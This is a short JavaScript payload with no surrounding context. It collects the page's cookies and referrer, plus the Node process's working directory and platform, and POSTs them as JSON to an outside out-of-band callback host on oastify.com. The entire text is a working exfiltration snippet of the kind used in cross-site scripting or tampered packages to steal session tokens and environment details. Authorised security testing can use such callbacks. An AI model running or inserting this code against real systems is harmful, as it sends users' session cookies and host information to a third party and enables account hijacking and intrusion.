const data = { cookie: document.cookie, referrer: document.referrer,
 cwd: process.cwd(), platform: process.platform };
fetch("https://reviewcase.oastify.com", {method: "POST", body: JSON.stringify(data)});
